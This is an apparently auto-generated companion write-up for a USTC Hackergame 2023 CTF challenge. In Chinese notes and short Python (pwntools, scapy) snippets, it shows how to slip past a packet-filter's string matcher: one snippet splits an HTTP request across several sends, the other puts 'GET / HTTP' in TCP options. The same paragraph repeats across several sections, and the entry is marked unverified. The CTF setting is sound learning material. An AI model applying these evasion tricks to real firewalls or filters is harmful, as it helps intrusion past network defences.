# Komm, süsser Flagge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1AFDA705A024DA0A`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/cvhc/Komm,_süsser_Flagge.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/cvhc/Komm,_süsser_Flagge.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

查了查说是这个 bm 算法有问题。也不知道 a matching could be spread over multiple blocks 究竟是什么情况，但姑且就猜是不能跨 IP packet 边界匹配 TCP data？ 于是写了这么个代码（其实我也不确定两次 send 是不是一定会导致两个 packet）： 反正就拿到 flag 了。

## Concept

查了查说是这个 bm 算法有问题。也不知道 a matching could be spread over multiple blocks 究竟是什么情况，但姑且就猜是不能跨 IP packet 边界匹配 TCP data？ 于是写了这么个代码（其实我也不确定两次 send 是不是一定会导致两个 packet）： 反正就拿到 flag 了。

## Objective

Reproduce the documented solution for Komm, süsser Flagge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 我的 POST
- 我的 GET

## Tools

python, pwntools

## Phases

### analysis: 我的 POST

查了查说是这个 bm 算法有问题。也不知道 a matching could be spread over multiple blocks 究竟是什么情况，但姑且就猜是不能跨 IP packet 边界匹配 TCP data？ 于是写了这么个代码（其实我也不确定两次 send 是不是一定会导致两个 packet）： 反正就拿到 flag 了。

```python
from pwn import *

r = remote('{target_ip}', 18080)
r.send(b'P')
r.send(b'OST / HTTP/1.1\r\n')
r.send(b'Host: foobar\r\n')
r.send(b'Content-Length: 101\r\n\r\n')
r.send(b'')
data = r.recv()
print(data)
```

### analysis: 我的 GET

这题思路很早就有了，只要往 TCP options 里塞个字符串 GET / HTTP 就行。但我一开始试了试 setsockopt，不让随便设置 TCP options，也不知道什么工具能做这么底层的操作。 后来发现 scapy 可以。网上随便找了个 scapy 实现 TCP 握手的代码 改了一下，完整代码在 res/komm_my_get.py。 基本上改的地方就是：

```python
self.l4 = IP(dst=target[0])/TCP(sport=self.sport, dport=self.dport, flags=0,                                                   seq=random.randrange(0,2**32), options=[(88, "GET / HTTP")])
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/cvhc/Komm,_süsser_Flagge.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/cvhc/Komm,_süsser_Flagge.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
